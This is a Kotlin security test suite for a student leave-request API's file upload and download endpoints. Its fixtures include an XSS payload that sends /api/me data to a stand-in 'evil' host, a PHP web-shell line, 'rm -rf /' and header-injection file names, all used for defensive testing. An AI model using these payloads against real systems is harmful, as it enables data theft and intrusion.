package vn.edu.actvn.kstudy.api.leave

import org.assertj.core.api.Assertions.assertThat
import org.junit.jupiter.api.Disabled
import org.junit.jupiter.api.Test
import org.springframework.test.web.servlet.result.MockMvcResultMatchers.status
import java.nio.file.Files
import java.nio.file.Path

// Tấn công qua tệp tải lên và tệp tải về. Bộ LeaveRequestTest đã phủ: exe/svg/html đội lốt ảnh, rỗng, quá lớn,
// quá nhiều tệp, tên "../../etc". Ở đây là các trường hợp biên (polyglot, magic bytes tối thiểu), header tải về,
// tên tệp độc hại, và tệp trên đĩa bị can thiệp.
//
// HÀNH VI THIẾT KẾ HIỆN TẠI (được test ghi lại): AttachmentStorage chỉ kiểm tra magic bytes ở ĐẦU tệp, không phân tích
// cấu trúc. Tệp "đầu là %PDF- nhưng thân là HTML/JS" vẫn được CHẤP NHẬN; an toàn nhờ việc luôn tải về với
// Content-Type đã xác định + attachment + nosniff + CSP default-src 'none'.
class LeaveUploadAttackTest : LeaveAttackTestBase() {

    private val pdfHtml = "%PDF-1.4\n<html><body><script>fetch('/api/me').then(r=>r.text()).then(t=>new Image().src='//evil/'+t)</script></body></html>".toByteArray()
    private val pdfJs = "%PDF-1.7\n/*<script>alert(document.domain)</script>*/".toByteArray()
    private val pngHtml = png.copyOf(8) + "<!DOCTYPE html><script>alert(1)</script>".toByteArray()
    private val jpegHtml = jpeg.copyOf(3) + "<html><img src=x onerror=alert(1)></html>".toByteArray()

    // ---- polyglot ----

    @Test
    fun `tep dau la magic PDF PNG JPEG nhung than la HTML hoac JS van duoc chap nhan, nhung luon tai ve nhu tep nhi phan`() {
        val sessionId = openSession()
        val cases = listOf(
            Triple(file("ho-so.html", pdfHtml, "text/html"), "application/pdf", "ho-so.pdf"),
            Triple(file("script.js", pdfJs, "application/javascript"), "application/pdf", "script.pdf"),
            Triple(file("anh.htm", pngHtml, "text/html"), "image/png", "anh.png"),
            Triple(file("anh.xhtml", jpegHtml, "application/xhtml+xml"), "image/jpeg", "anh.jpg"),
        )
        // Mỗi tệp một đơn riêng (mỗi sinh viên chỉ có một đơn chờ cho mỗi phiên), nên dùng ngày khác nhau
        cases.forEachIndexed { i, (upload, mime, shownName) ->
            val date = java.time.LocalDate.now(clock).plusDays(i + 1L).toString()
            val created = submit(classId, mapOf("reason" to reason, "leaveDate" to date), student, upload).andExpect(status().isCreated)
            val id = json<Int>(created, "$.id")
            val att = json<Int>(created, "$.attachments[0].id")
            // Loại và tên hiển thị do server quyết định, bỏ qua Content-Type/đuôi client gửi
            assertThat(json<String>(created, "$.attachments[0].contentType")).isEqualTo(mime)
            assertThat(json<String>(created, "$.attachments[0].fileName")).isEqualTo(shownName)

            for (token in listOf(student, teacher, admin)) {
                val r = get("/api/leave-requests/$id/attachments/$att", token).andReturn().response
                assertSafeDownload(r, mime)
                assertThat(r.contentAsByteArray).describedAs("nội dung được lưu và trả về nguyên vẹn").isEqualTo(upload.bytes)
            }
        }
        assertThat(sessionId).isPositive() // phiên chỉ để dữ liệu giống thực tế
    }

    @Test
    fun `tep chi co dung vai byte magic van duoc chap nhan (khong phan tich cau truc), con cat cut ngay trong magic thi bi tu choi`() {
        val onlyPdf = "%PDF-".toByteArray()
        val onlyJpeg = byteArrayOf(0xFF.toByte(), 0xD8.toByte(), 0xFF.toByte())
        val onlyPng = png.copyOf(8)                       // đúng 8 byte chữ ký PNG, không có chunk nào
        val truncatedPng = png.copyOf(8) + byteArrayOf(0, 0, 0, 0x0D, 0x49, 0x48) // cắt giữa chunk IHDR

        listOf(
            Triple(onlyPdf, "application/pdf", 1L),
            Triple(onlyJpeg, "image/jpeg", 2L),
            Triple(onlyPng, "image/png", 3L),
            Triple(truncatedPng, "image/png", 4L),
        ).forEach { (bytes, mime, day) ->
            val date = java.time.LocalDate.now(clock).plusDays(day).toString()
            val created = submit(classId, mapOf("reason" to reason, "leaveDate" to date), student, file("a.bin", bytes)).andExpect(status().isCreated)
            val r = get("/api/leave-requests/${json<Int>(created, "$.id")}/attachments/${json<Int>(created, "$.attachments[0].id")}", student).andReturn().response
            assertSafeDownload(r, mime)
            assertThat(r.contentAsByteArray).isEqualTo(bytes)
        }

        // Cắt cụt NGAY TRONG magic: không còn nhận ra được loại tệp
        val before = count("SELECT count(*) FROM leave_requests")
        val date = java.time.LocalDate.now(clock).plusDays(10).toString()
        listOf(
            "%PDF".toByteArray(),                         // thiếu dấu '-'
            byteArrayOf(0xFF.toByte(), 0xD8.toByte()),    // JPEG thiếu 1 byte
            png.copyOf(7),                                // PNG thiếu 1 byte chữ ký
            byteArrayOf(0x89.toByte()),
        ).forEach { bytes ->
            submit(classId, mapOf("reason" to reason, "leaveDate" to date), student, file("a.png", bytes, "image/png"))
                .andExpect(status().isUnsupportedMediaType)
        }
        assertThat(count("SELECT count(*) FROM leave_requests")).isEqualTo(before)
    }

    @Test
    fun `magic khong nam o dau tep, sai chu hoa thuong hoac la dinh dang khac deu bi tu choi`() {
        val rejected = mapOf(
            "BOM + PDF" to byteArrayOf(0xEF.toByte(), 0xBB.toByte(), 0xBF.toByte()) + "%PDF-1.4".toByteArray(),
            "xuống dòng + PDF" to "\n%PDF-1.4".toByteArray(),
            "khoảng trắng + PDF" to " %PDF-1.4".toByteArray(),
            "pdf viết thường" to "%pdf-1.4".toByteArray(),
            "HTML rồi mới tới magic PDF" to "<html></html>%PDF-1.4".toByteArray(),
            "PHP rồi PNG" to "<?php system(\$_GET[0]); ?>".toByteArray() + png,
            "GIF" to "GIF89a<script>alert(1)</script>".toByteArray(),
            "WebP" to "RIFF\u0000\u0000\u0000\u0000WEBPVP8 ".toByteArray(),
            "ZIP/Office" to "PK\u0003\u0004[Content_Types].xml".toByteArray(),
            "shell script" to "#!/bin/sh\nrm -rf /".toByteArray(),
            "byte null đầu tệp" to byteArrayOf(0) + pdf,
            "SVG có XML prolog" to "<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>".toByteArray(),
        )
        val date = java.time.LocalDate.now(clock).plusDays(1).toString()
        rejected.forEach { (label, bytes) ->
            val r = submit(classId, mapOf("reason" to reason, "leaveDate" to date), student, file("hop-le.pdf", bytes, "application/pdf")).reply()
            assertThat(r.status).describedAs(label).isEqualTo(415)
            assertThat(r.code).describedAs(label).isEqualTo("UNSUPPORTED_FILE_TYPE")
        }
        assertThat(count("SELECT count(*) FROM leave_requests")).isZero()
        assertThat(filesOnDisk()).isEmpty()
    }

    // ---- header tải về ----

    @Test
    fun `tai ve luon co Content-Type an toan, no-store, nosniff, attachment voi moi loai tep va moi vai tro, ke ca khi doi Accept`() {
        val sessionId = openSession()
        val created = submit(classId, session(sessionId), student, file("a.png", png), file("b.pdf", pdf), file("c.jpg", jpeg)).andExpect(status().isCreated)
        val id = json<Int>(created, "$.id")
        val atts = json<List<Int>>(created, "$.attachments[*].id")
        val mimes = listOf("image/png", "application/pdf", "image/jpeg")
        val bodies = listOf(png, pdf, jpeg)

        for (token in listOf(student, teacher, admin)) {
            atts.forEachIndexed { i, att ->
                val r = get("/api/leave-requests/$id/attachments/$att", token).andReturn().response
                assertSafeDownload(r, mimes[i])
                assertThat(r.contentAsByteArray).isEqualTo(bodies[i])
                assertThat(r.getHeader("Content-Disposition")).startsWith("attachment")
            }
        }
        // Cố ép trả về HTML bằng Accept hoặc đuôi trên URL: không bao giờ ra text/html
        for (accept in listOf("text/html", "text/html,application/xhtml+xml,*/*;q=0.8", "image/svg+xml")) {
            val r = mockMvc.perform(
                org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get("/api/leave-requests/$id/attachments/${atts[1]}")
                    .header("Authorization", "Bearer $student").header("Accept", accept)
            ).completeAsync().andReturn().response
            assertThat(r.getHeader("Content-Type").orEmpty().lowercase()).describedAs("Accept: $accept").doesNotContain("html", "svg")
            assertThat(r.status).describedAs("Accept: $accept").isLessThan(500)
            if (r.status == 200) assertSafeDownload(r, "application/pdf")
        }
        for (suffix in listOf(".html", ".svg", "/")) {
            val r = get("/api/leave-requests/$id/attachments/${atts[1]}$suffix", student).andReturn().response
            assertThat(r.status).describedAs("hậu tố $suffix").isBetween(400, 499)
            assertThat(r.getHeader("Content-Type").orEmpty().lowercase()).describedAs("hậu tố $suffix").doesNotContain("html")
        }
        // Lỗi 404 cũng là JSON, không bao giờ là HTML
        val notFound = get("/api/leave-requests/$id/attachments/999999", student).andExpect(status().isNotFound).andReturn().response
        assertThat(notFound.getHeader("Content-Type")).startsWith("application/json")
    }

    // ---- tên tệp độc hại ----

    @Test
    fun `ten tep co CRLF, bidi, dau nhay, qua dai bi lam sach, header tai ve khong bi chen`() {
        val evilNames = listOf(
            "x\r\nSet-Cookie: session=hacked\r\nX-Injected: 1.png",
            "\u202Egnp.exe",                                   // ký tự đảo chiều (RLO) để giả đuôi tệp
            "a\".pdf\"; filename=\"b.exe",
            "ten;dai;dau;cham;phay.png",
            "a".repeat(400) + ".png",
            "....png",
            "...",
            "a.php.png",
            "<script>alert(1)</script>.png",
            "C:\\Windows\\System32\\cmd.exe",
            "con\u0000.png",
        )
        evilNames.forEachIndexed { i, name ->
            val date = java.time.LocalDate.now(clock).plusDays(i + 1L).toString()
            val created = submit(classId, mapOf("reason" to reason, "leaveDate" to date), student, file(name, png)).andExpect(status().isCreated)
            val shown = json<String>(created, "$.attachments[0].fileName")
            assertThat(shown).describedAs("tên gốc: ${name.take(40)}").matches("[\\p{L}\\p{N} _-]+\\.png").hasSizeLessThanOrEqualTo(84)

            val r = get("/api/leave-requests/${json<Int>(created, "$.id")}/attachments/${json<Int>(created, "$.attachments[0].id")}", student).andReturn().response
            assertSafeDownload(r, "image/png")
            val disposition = r.getHeader("Content-Disposition")!!
            assertThat(disposition).describedAs("tên gốc: ${name.take(40)}").doesNotContain("\r", "\n", "\u202E", "\u0000")
            assertThat(r.getHeaders("Set-Cookie")).isEmpty()
            assertThat(r.getHeader("X-Injected")).isNull()
        }
    }

    // ---- tệp trên đĩa bị can thiệp ----

    @Test
    fun `tep tren dia bi sua bit thi tai ve loi chung chung khong lo chi tiet, tep bi mat thi 404`() {
        val sessionId = openSession()
        val created = submit(classId, session(sessionId), student, file("a.png", png), file("b.pdf", pdf)).andExpect(status().isCreated)
        val id = json<Int>(created, "$.id")
        val (png1, pdf1) = json<List<Int>>(created, "$.attachments[*].id")
        val storedNames = jdbc.queryForList("SELECT stored_name FROM leave_request_attachments ORDER BY id", String::class.java)

        // Kẻ có quyền ghi vào thư mục lưu trữ sửa một ký tự ở giữa phần mã hóa
        val target = Path.of(storageDir).resolve(storedNames[0])
        val text = Files.readString(target)
        val mid = text.length / 2
        Files.writeString(target, text.substring(0, mid) + (if (text[mid] == 'A') 'B' else 'A') + text.substring(mid + 1))
        val tampered = get("/api/leave-requests/$id/attachments/$png1", student).andReturn().response
        // GCM phát hiện bị sửa: không trả nội dung rác. Lỗi phải chung chung, không lộ đường dẫn/stack/tên thuật toán.
        assertThat(tampered.status).isEqualTo(500)
        val tamperedBody = tampered.getContentAsString(Charsets.UTF_8)
        assertThat(tamperedBody).contains("INTERNAL_ERROR").doesNotContain(storageDir, storedNames[0], "javax", "java.", "GCM", "AEAD", "Tag mismatch", "Exception")
        assertThat(tamperedBody).doesNotContain("SECRET-MARKER")

        // Mất tệp: 404 chung chung, không lộ tên UUID hay thư mục
        Files.delete(Path.of(storageDir).resolve(storedNames[1]))
        val missing = get("/api/leave-requests/$id/attachments/$pdf1", student).andExpect(status().isNotFound).bodyText()
        assertThat(missing).doesNotContain(storageDir, storedNames[1])
    }

    // PHÁT HIỆN L2 (mức thấp, tăng cường phòng thủ, CHƯA LÀM): ciphertext không gắn với tên tệp/đơn (không có AAD;
    // cột sha256 đã bị bỏ ở V4 nên cách sửa là AAD cho AES-GCM). Kẻ có quyền GHI vào thư mục lưu trữ có thể đổi chỗ hai tệp
    // đã mã hóa: sinh viên A tải "tệp của mình" và nhận tệp của sinh viên B (200, nội dung lạ, vẫn đúng khóa GCM).
    @Disabled("L2 chưa làm: AES-GCM chưa có AAD gắn ciphertext với đơn/tệp, đổi chỗ hai tệp trên đĩa làm lộ tệp của người khác (cần quyền ghi vào thư mục lưu trữ). Bỏ @Disabled khi đã thêm AAD (CryptoService.encrypt(plain, aad)).")
    @Test
    fun `hai tep tren dia bi doi cho thi khong duoc tra noi dung cua nguoi khac`() {
        val a = createRequest(student, mapOf("reason" to reason, "leaveDate" to java.time.LocalDate.now(clock).plusDays(1).toString()), file("a.png", png))
        val b = createRequest(classmate, mapOf("reason" to reason, "leaveDate" to java.time.LocalDate.now(clock).plusDays(1).toString()), file("b.pdf", pdf))
        val attA = jdbc.queryForObject("SELECT id FROM leave_request_attachments WHERE leave_request_id = ?", Long::class.java, a)!!
        val nameA = jdbc.queryForObject("SELECT stored_name FROM leave_request_attachments WHERE leave_request_id = ?", String::class.java, a)!!
        val nameB = jdbc.queryForObject("SELECT stored_name FROM leave_request_attachments WHERE leave_request_id = ?", String::class.java, b)!!
        val pa = Path.of(storageDir).resolve(nameA)
        val pb = Path.of(storageDir).resolve(nameB)
        val tmp = Path.of(storageDir).resolve("swap.tmp")
        Files.move(pa, tmp); Files.move(pb, pa); Files.move(tmp, pb)

        val r = get("/api/leave-requests/$a/attachments/$attA", student).andReturn().response
        assertThat(r.contentAsByteArray).describedAs("sinh viên A không được nhận tệp của sinh viên B").isNotEqualTo(pdf)
    }

    // ---- toàn vẹn khi lỗi I/O ----

    // ĐÃ SỬA (L1): Files.write/createDirectories ném IOException (ngoại lệ checked) mà @Transactional mặc định KHÔNG rollback,
    // nên trước đây đơn đã INSERT bị COMMIT dù lưu tệp lỗi. Giờ submit có rollbackFor = Exception và AttachmentStorage.save
    // đổi lỗi I/O thành UncheckedIOException.
    @Test
    fun `loi luu tep tren dia thi khong de lai don nua voi, gui lai duoc`() {
        // Biến thư mục lưu trữ thành một TỆP thường: mọi lần ghi tệp đều lỗi I/O (giống đĩa đầy/hỏng quyền)
        val dir = Path.of(storageDir)
        dir.toFile().deleteRecursively()
        Files.createFile(dir)
        val sessionId = openSession()

        val failed = submit(classId, session(sessionId), student, file("a.png", png)).andReturn().response
        assertThat(failed.status).isEqualTo(500)
        assertThat(failed.getContentAsString(Charsets.UTF_8)).doesNotContain(storageDir)

        assertThat(count("SELECT count(*) FROM leave_requests")).describedAs("không được có đơn nửa vời").isZero()
        assertThat(count("SELECT count(*) FROM audit_logs WHERE action = 'LEAVE_REQUESTED'")).isZero()

        // Khôi phục đĩa: sinh viên gửi lại được ngay, không bị kẹt bởi "đơn đang chờ" ma
        Files.delete(dir)
        submit(classId, session(sessionId), student, file("a.png", png)).andExpect(status().isCreated)
    }
}
